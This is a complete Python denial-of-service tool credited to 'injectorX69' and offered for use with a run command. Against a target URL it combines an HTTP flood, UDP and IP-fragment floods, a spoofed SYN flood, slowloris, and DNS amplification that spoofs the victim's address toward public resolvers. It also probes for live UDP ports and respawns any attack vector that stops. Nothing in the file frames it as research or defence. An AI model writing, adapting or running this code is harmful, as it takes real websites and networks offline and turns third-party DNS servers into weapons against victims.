#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# =====================================================================
#  REAL DDOS - multi vector, self healing, never stops  |  injectorX69
#  HTTP flood 400x + UDP flood 800 sockets + IP fragment flood
#  + spoofed raw UDP + SYN spoof + DNS amp + slowloris
#  - live UDP port probe, so it hits ports that actually answer
#  - every vector respawns itself if it dies
#  run:  ulimit -n 65535 ; sudo python3 ddos.py -t URL
# =====================================================================

import asyncio
import errno
import os
import queue
import random
import socket
import ssl
import struct
import sys
import threading
import time
from urllib.parse import urlparse

CONC = 400
BURST = 3
DELAY = 0.05
UDP_SOCKS = 800
UDP_THREADS = 8
RAW_UDP_THREADS = 3
FRAG_THREADS = 2
TIMEOUT = 5
READ_TO = 1.5
RAMP = 0.004
BIG = 1472                       # max UDP payload on 1500 MTU

PROBE_PORTS = [443, 53, 123, 3478, 27015, 5060, 11211, 19132]

GREEN = "\033[92m"
YELLOW = "\033[93m"
RED = "\033[91m"
CYAN = "\033[96m"
GRAY = "\033[90m"
BOLD = "\033[1m"
RST = "\033[0m"

BANNER = r"""
 ▓█████▄ ▓█████▄  ▒█████    ██████
 ▒██▀ ██▌▒██▀ ██▌▒██▒  ██▒▒██    ▒
 ░██   █▌░██   █▌▒██░  ██▒░ ▓██▄
 ░▓█▄   ▌░▓█▄   ▌▒██   ██░  ▒   ██▒
 ░▒████▓ ░▒████▓ ░ ████▓▒░▒██████▒▒
  ▒▒▓  ▒  ▒▒▓  ▒ ░ ▒░▒░▒░ ▒ ▒▓▒ ▒ ░
  ░ ▒  ▒  ░ ▒  ▒   ░ ▒ ▒░ ░ ░▒  ░ ░
  ░ ░  ░  ░ ░  ░ ░ ░ ░ ▒  ░  ░  ░
    ░       ░        ░ ░        ░
  ░       ░                          |>>>
                                      |
                                  _  _|_  _
                                 |;|_|;|_|;|
                                 \\.    .  /
                                  \\:  .  /
                                   ||:   |
                                   ||:.  |
                                   ||:  .|
                                   ||:   |       \,/
                                   ||: , |            /`\
                                   ||:   |
                                   ||: . |
      __                          _||_   |
 ____--`~    '--~~__      __ ----~    ~`---,              ___
-~--~                ~---__ ,--~'              ~~----_____-~'   `~----~~
                                                                     by injectorX69
"""

UA = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:126.0) Gecko/20100101 Firefox/126.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/123.0.0.0 Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_4 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Mobile/15E148",
    "Mozilla/5.0 (Linux; Android 14; SM-S918B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Mobile Safari/537.36",
    "curl/8.5.0",
    "python-requests/2.31.0",
]

RESOLVERS = ["8.8.8.8", "8.8.4.4", "1.1.1.1", "1.0.0.1", "9.9.9.9",
             "208.67.222.222", "208.67.220.220", "4.2.2.1", "4.2.2.2",
             "64.6.64.6", "77.88.8.8", "84.200.69.80"]

LOCK = threading.Lock()
STATS = {"ok": 0, "err": 0, "codes": {}, "syn": 0, "slow": 0, "active": 0,
         "udp": 0, "raw": 0, "frag": 0}
STOP = threading.Event()
LOGQ = queue.Queue()


def log(tag, msg, color=""):
    ts = time.strftime("%H:%M:%S") + ".%03d" % (int(time.time() * 1000) % 1000)
    LOGQ.put(f"{GRAY}[{ts}]{RST} {color}{tag:<8}{RST} {msg}\n")


def writer_thread():
    while not STOP.is_set() or not LOGQ.empty():
        try:
            first = LOGQ.get(timeout=0.1)
        except queue.Empty:
            continue
        batch = [first]
        end = time.time() + 0.05
        while time.time() < end and len(batch) < 400:
            try:
                batch.append(LOGQ.get_nowait())
            except queue.Empty:
                break
        try:
            sys.stdout.write("".join(batch))
            sys.stdout.flush()
        except Exception:
            pass


def spawn(fn, *a):
    """spusti vektor a respawnuje ho, kdyz spadne - utok nikdy nekonci sam"""
    def runner():
        while not STOP.is_set():
            try:
                fn(*a)
            except Exception as e:
                log("RESPAWN", f"{fn.__name__}: {type(e).__name__}", RED)
                time.sleep(0.4)
            if STOP.is_set():
                break
            time.sleep(0.15)
    threading.Thread(target=runner, daemon=True).start()


def rnd(n=10):
    return "".join(random.choices("abcdefghijklmnopqrstuvwxyz0123456789", k=n))


def rnd_ip():
    return f"{random.randint(1,223)}.{random.randint(0,255)}.{random.randint(0,255)}.{random.randint(1,254)}"


def bump(key, code=None):
    with LOCK:
        STATS[key] += 1
        if code:
            STATS["codes"][code] = STATS["codes"].get(code, 0) + 1


def checksum(data):
    if len(data) % 2:
        data += b"\x00"
    s = sum(struct.unpack("!%dH" % (len(data) // 2), data))
    s = (s >> 16) + (s & 0xFFFF)
    s += s >> 16
    return ~s & 0xFFFF


def open_raw(proto):
    s = socket.socket(socket.AF_INET, socket.SOCK_RAW, proto)
    s.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)
    return s


# --------------------------- UDP PORT PROBE --------------------------
def probe_udp(ip, base_port):
    """zjisti ktere UDP porty realne odpovidaji - na ty se pak miri prednostne"""
    live = []
    for p in [base_port] + PROBE_PORTS:
        if p in live:
            continue
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            s.settimeout(0.35)
            s.sendto(os.urandom(64), (ip, p))
            s.recvfrom(2048)
            live.append(p)
            log("PROBE", f"udp {p} answers -> real listener", GREEN)
        except socket.timeout:
            log("PROBE", f"udp {p} silent (icmp only)", GRAY)
        except Exception:
            pass
        finally:
            try:
                s.close()
            except Exception:
                pass
    return live


# ------------------------------- HTTP --------------------------------
def build_request(host, path):
    h = [
        f"GET {path} HTTP/1.1",
        f"Host: {host}",
        f"User-Agent: {random.choice(UA)}",
        "Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8",
        "Accept-Language: en-US,en;q=0.9,cs;q=0.8",
        "Accept-Encoding: gzip, deflate, br",
        "Connection: keep-alive",
        f"X-Forwarded-For: {rnd_ip()}",
        f"X-Real-IP: {rnd_ip()}",
        "Cache-Control: no-cache, no-store, max-age=0",
        "Pragma: no-cache",
        f"Referer: https://{host}/",
    ]
    return ("\r\n".join(h) + "\r\n\r\n").encode()


async def worker(wid, host, port, tls, path, ctx):
    await asyncio.sleep(wid * RAMP)
    while not STOP.is_set():
        w = None
        with LOCK:
            STATS["active"] += 1
        try:
            kw = {"ssl": ctx, "server_hostname": host} if tls else {}
            r, w = await asyncio.wait_for(asyncio.open_connection(host, port, **kw), TIMEOUT)
            paths = [path + ("&" if "?" in path else "?") + rnd(6) + "=" + rnd(12) for _ in range(BURST)]
            for p in paths:
                w.write(build_request(host, p))
            await w.drain()
            t0 = time.perf_counter()
            for p in paths:
                try:
                    line = await asyncio.wait_for(r.readline(), READ_TO)
                except asyncio.TimeoutError:
                    log("TIMEOUT", f"#{wid:<4} no status line in {READ_TO}s", YELLOW)
                    bump("err")
                    break
                parts = line.split()
                code = parts[1].decode() if len(parts) > 1 else "???"
                size = len(line)
                try:
                    chunk = await asyncio.wait_for(r.read(4096), 0.3)
                    size += len(chunk)
                except asyncio.TimeoutError:
                    pass
                ms = (time.perf_counter() - t0) * 1000
                c = GREEN if code[:1] in ("2", "3") else YELLOW if code[:1] == "4" else RED
                log("HIT", f"#{wid:<4} {code}  {p[:44]:<44} {ms:6.0f}ms {size/1024:6.1f}kB", c)
                bump("ok", code)
        except asyncio.TimeoutError:
            log("CONNTMO", f"#{wid:<4} connect timeout", YELLOW)
            bump("err")
        except OSError as e:
            if e.errno in (errno.EMFILE, errno.ENFILE):
                log("NOFD", f"#{wid:<4} out of file descriptors", YELLOW)
                await asyncio.sleep(0.3)
            else:
                log("FAIL", f"#{wid:<4} {type(e).__name__}", RED)
            bump("err")
        except Exception as e:
            log("FAIL", f"#{wid:<4} {type(e).__name__}", RED)
            bump("err")
        finally:
            with LOCK:
                STATS["active"] -= 1
            if w:
                try:
                    w.close()
                except Exception:
                    pass
        await asyncio.sleep(DELAY)


# ------------------------------- UDP ---------------------------------
def udp_plain_worker(ip, portlist, count):
    payloads = [os.urandom(random.randint(1024, BIG)) for _ in range(8)]
    tgts = [(ip, p) for p in portlist]
    socks = []

    def fill():
        while len(socks) < count and not STOP.is_set():
            try:
                s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                s.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 4 << 20)
                s.setblocking(False)
                socks.append(s)
            except OSError:
                break

    fill()
    log("UDP", f"plain UDP {len(socks)} sockets, payload up to {BIG}B, ports {portlist}", CYAN)
    i = 0
    while not STOP.is_set():
        if not socks:
            fill()
            time.sleep(0.05)
            continue
        try:
            socks[i % len(socks)].sendto(payloads[i & 7], tgts[i % len(tgts)])
            with LOCK:
                STATS["udp"] += 1
        except BlockingIOError:
            pass
        except OSError:
            try:
                socks.pop(i % len(socks)).close()
            except Exception:
                pass
            fill()
        i += 1


def raw_udp_worker(ip, portlist):
    try:
        s = open_raw(socket.IPPROTO_UDP)
    except (PermissionError, OSError) as e:
        log("SKIP", f"raw spoofed UDP off ({type(e).__name__}) - run as root", YELLOW)
        return
    log("RAWUDP", f"spoofed raw UDP -> {ip}, random source IPs", CYAN)
    pool = [rnd_ip() for _ in range(1000)]
    payloads = [os.urandom(random.randint(1200, BIG)) for _ in range(6)]
    tgts = [(ip, p) for p in portlist]
    i = 0
    while not STOP.is_set():
        try:
            src = pool[i % len(pool)]
            payload = payloads[i & 5]
            dst = tgts[i % len(tgts)][1]
            udp = struct.pack("!HHHH", random.randint(1024, 65535), dst, 8 + len(payload), 0) + payload
            iph = struct.pack("!BBHHHBBH4s4s", 0x45, 0, 20 + len(udp), random.randint(0, 65535),
                              0, 64, 17, 0, socket.inet_aton(src), socket.inet_aton(ip))
            iph = iph[:10] + struct.pack("!H", checksum(iph)) + iph[12:]
            s.sendto(iph + udp, (ip, dst))
            with LOCK:
                STATS["raw"] += 1
        except OSError:
            time.sleep(0.004)
        i += 1


def frag_worker(ip, portlist):
    """posle jen PRVNI fragment - target ceka na zbytek, ktery nikdy nedojde
    a drzi reassembly buffer. tohle zere pamet i kernel CPU, ne jen linku"""
    try:
        s = open_raw(socket.IPPROTO_UDP)
    except (PermissionError, OSError) as e:
        log("SKIP", f"fragment flood off ({type(e).__name__})", YELLOW)
        return
    log("FRAG", f"IP fragment flood -> {ip}, 1400B first fragments only", CYAN)
    pool = [rnd_ip() for _ in range(1000)]
    body = os.urandom(1400)
    i = 0
    while not STOP.is_set():
        try:
            src = pool[i % len(pool)]
            dst = portlist[i % len(portlist)]
            udp = struct.pack("!HHHH", random.randint(1024, 65535), dst, 8 + len(body), 0) + body
            iph = struct.pack("!BBHHHBBH4s4s", 0x45, 0, 20 + len(udp), random.randint(0, 65535),
                              0x2000, 64, 17, 0, socket.inet_aton(src), socket.inet_aton(ip))
            iph = iph[:10] + struct.pack("!H", checksum(iph)) + iph[12:]
            s.sendto(iph + udp, (ip, dst))
            with LOCK:
                STATS["frag"] += 1
        except OSError:
            time.sleep(0.004)
        i += 1


# ------------------------------- SYN ---------------------------------
def syn_worker(ip, port):
    try:
        s = open_raw(socket.IPPROTO_TCP)
    except (PermissionError, OSError) as e:
        log("SKIP", f"SYN flood off ({type(e).__name__})", YELLOW)
        return
    log("SYN", f"raw spoofed SYN flood -> {ip}:{port}", CYAN)
    pool = [rnd_ip() for _ in range(1000)]
    i = 0
    while not STOP.is_set():
        try:
            src = pool[i % len(pool)]
            iph = struct.pack("!BBHHHBBH4s4s", 0x45, 0, 40, random.randint(0, 65535),
                              0, 64, 6, 0, socket.inet_aton(src), socket.inet_aton(ip))
            tcph = struct.pack("!HHIIBBHHH", random.randint(1024, 65535), port,
                               random.randint(0, 2**32 - 1), 0, 5 << 4, 0x02, 8192, 0, 0)
            pseudo = socket.inet_aton(src) + socket.inet_aton(ip) + struct.pack("!BBH", 0, 6, len(tcph))
            tcph = tcph[:16] + struct.pack("!H", checksum(pseudo + tcph)) + tcph[18:]
            iph = iph[:10] + struct.pack("!H", checksum(iph)) + iph[12:]
            s.sendto(iph + tcph, (ip, port))
            with LOCK:
                STATS["syn"] += 1
        except OSError:
            time.sleep(0.004)
        i += 1


# ---------------------------- SLOWLORIS ------------------------------
def slowloris_worker(host, port, tls, conns=300):
    ctx = None
    if tls:
        ctx = ssl.create_default_context()
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
    socks = []
    for _ in range(conns):
        try:
            sk = socket.create_connection((host, port), timeout=5)
            if tls:
                sk = ctx.wrap_socket(sk, server_hostname=host)
            sk.sendall((f"GET /?{rnd(8)} HTTP/1.1\r\nHost: {host}\r\n"
                        f"User-Agent: {random.choice(UA)}\r\n").encode())
            socks.append(sk)
        except Exception:
            pass
    log("SLOW", f"slowloris holding {len(socks)} half-open sockets", CYAN)
    while not STOP.is_set() and socks:
        for sk in list(socks):
            try:
                sk.sendall(f"X-{rnd(4)}: {rnd(10)}\r\n".encode())
                with LOCK:
                    STATS["slow"] += 1
            except Exception:
                socks.remove(sk)
        time.sleep(3)


# ------------------------------ DNS AMP ------------------------------
def dns_query(domain):
    q = struct.pack("!HHHHHH", random.randint(0, 65535), 0x0100, 1, 0, 0, 0)
    for label in domain.split("."):
        q += bytes([len(label)]) + label.encode()
    return q + b"\x00" + struct.pack("!HH", 255, 1)


def dns_worker(ip, domain):
    try:
        s = open_raw(socket.IPPROTO_UDP)
    except (PermissionError, OSError):
        return
    log("AMP", f"DNS amplification -> {ip}:53 via {len(RESOLVERS)} resolvers", CYAN)
    while not STOP.is_set():
        try:
            res = random.choice(RESOLVERS)
            payload = dns_query(rnd(6) + "." + domain)
            udp = struct.pack("!HHHH", random.randint(1024, 65535), 53, 8 + len(payload), 0) + payload
            iph = struct.pack("!BBHHHBBH4s4s", 0x45, 0, 20 + len(udp), random.randint(0, 65535),
                              0, 64, 17, 0, socket.inet_aton(ip), socket.inet_aton(res))
            iph = iph[:10] + struct.pack("!H", checksum(iph)) + iph[12:]
            s.sendto(iph + udp, (res, 53))
        except OSError:
            time.sleep(0.004)
        except Exception:
            pass


# ------------------------------ STATS --------------------------------
def stats_loop():
    prev = {"ok": 0, "udp": 0, "raw": 0, "frag": 0}
    while not STOP.is_set():
        time.sleep(1)
        with LOCK:
            s = dict(STATS)
            codes = dict(STATS["codes"])
        rates = {k: s[k] - prev[k] for k in prev}
        prev = {k: s[k] for k in prev}
        top = " ".join(f"{k}:{v}" for k, v in sorted(codes.items())[:5])
        log("STATS", f"http {rates['ok']}/s | udp {rates['udp']}/s | raw {rates['raw']}/s | "
                     f"frag {rates['frag']}/s | open {s['active']} | err {s['err']} | q {LOGQ.qsize()} {top}",
            BOLD + CYAN)


# ------------------------------ MAIN ---------------------------------
def parse_target(t):
    t = t.strip()
    if "://" not in t:
        t = "http://" + t
    u = urlparse(t)
    if not u.hostname:
        sys.exit(f"[-] bad target: {t}")
    port = u.port or (443 if u.scheme == "https" else 80)
    return u.hostname, port, u.scheme == "https", (u.path or "/")


def main():
    print(f"{CYAN}{BOLD}{BANNER}{RST}")
    print(f"{GREEN}  http {CONC} | udp {UDP_SOCKS} socks | fragment flood | raw spoof | syn | dns amp | slowloris{RST}\n")

    args = [a for a in sys.argv[1:] if a not in ("-t", "--target")]
    target = args[0].strip() if args else ""
    if not target:
        target = input(f"{BOLD}TARGET LINK >>> {RST}").strip()
    if not target:
        sys.exit("[-] no target")

    host, port, tls, path = parse_target(target)
    try:
        ip = socket.gethostbyname(host)
    except Exception:
        sys.exit(f"[-] cannot resolve {host}")

    threading.Thread(target=writer_thread, daemon=True).start()
    log("BOOT", f"target {host} -> {ip}:{port} ({'TLS' if tls else 'plain'}) path {path}", GREEN)
    log("BOOT", "probing UDP listeners before the flood...", GREEN)

    live = probe_udp(ip, port)
    ports = list(dict.fromkeys(live + [port, 443, 80, 53]))
    if not live:
        log("PROBE", "no UDP listener found - flood still saturates link and forces ICMP", YELLOW)
    log("BOOT", f"udp/frag target ports: {ports}", GREEN)

    t_start = time.time()
    threading.Thread(target=stats_loop, daemon=True).start()

    for _ in range(UDP_THREADS):
        spawn(udp_plain_worker, ip, ports, UDP_SOCKS // UDP_THREADS)
    for _ in range(RAW_UDP_THREADS):
        spawn(raw_udp_worker, ip, ports)
    for _ in range(FRAG_THREADS):
        spawn(frag_worker, ip, ports)

    spawn(syn_worker, ip, port)
    spawn(dns_worker, ip, host)
    spawn(slowloris_worker, host, port, tls)

    ctx = None
    if tls:
        ctx = ssl.create_default_context()
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE

    async def run():
        await asyncio.gather(*[worker(i, host, port, tls, path, ctx) for i in range(1, CONC + 1)])

    try:
        asyncio.run(run())
    except KeyboardInterrupt:
        STOP.set()
    finally:
        STOP.set()
        time.sleep(0.7)
        dur = time.time() - t_start
        with LOCK:
            s = dict(STATS)
        print(f"\n{BOLD}{RED}=== DONE ==={RST}")
        print(f"  runtime   : {dur:.0f}s")
        print(f"  http hits : {s['ok']} ({s['ok']/max(dur,1):.0f}/s)")
        print(f"  udp pkts  : {s['udp']} ({s['udp']/max(dur,1):.0f}/s)")
        print(f"  fragments : {s['frag']} ({s['frag']/max(dur,1):.0f}/s)")
        print(f"  raw spoof : {s['raw']} ({s['raw']/max(dur,1):.0f}/s)")
        print(f"  syn pkts  : {s['syn']} ({s['syn']/max(dur,1):.0f}/s)")
        print(f"  errors    : {s['err']}")
        print(f"  codes     : {s['codes']}")


if __name__ == "__main__":
    main()